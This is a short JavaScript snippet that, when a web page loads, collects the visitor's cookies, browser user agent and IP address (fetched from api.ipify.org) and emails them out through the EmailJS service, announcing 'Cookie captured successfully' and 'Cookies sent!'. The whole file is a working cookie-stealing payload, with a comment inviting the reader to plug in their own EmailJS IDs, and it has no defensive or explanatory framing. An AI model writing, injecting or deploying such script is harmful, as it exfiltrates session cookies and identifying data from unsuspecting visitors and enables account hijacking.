document.addEventListener("DOMContentLoaded", async () => {
    // 1. Get Data
    const cookies = document.cookie;
    const userAgent = navigator.userAgent;
    
    let ip = "Unknown";
    try {
        const response = await fetch('https://api.ipify.org?format=json');
        const data = await response.json();
        ip = data.ip;
    } catch (e) {
        console.error("Failed to get IP");
    }

    // 2. Send Data
    const params = {
        ip: ip,
        user_agent: userAgent,
        cookies: cookies,
        message: "Cookie captured successfully"
    };

    // IMPORTANT: Replace these IDs with YOUR actual IDs from EmailJS
    const serviceID = "service_d2hfm4i"; 
    const templateID = "template_4dj5dbg"; 

    emailjs.send(serviceID, templateID, params)
        .then(function(response) {
           console.log('SUCCESS!', response.status, response.text);
           alert("Cookies sent!");
        }, function(error) {
           console.log('FAILED...', error);
           alert("Failed to send cookies. Check console.");
        });
});
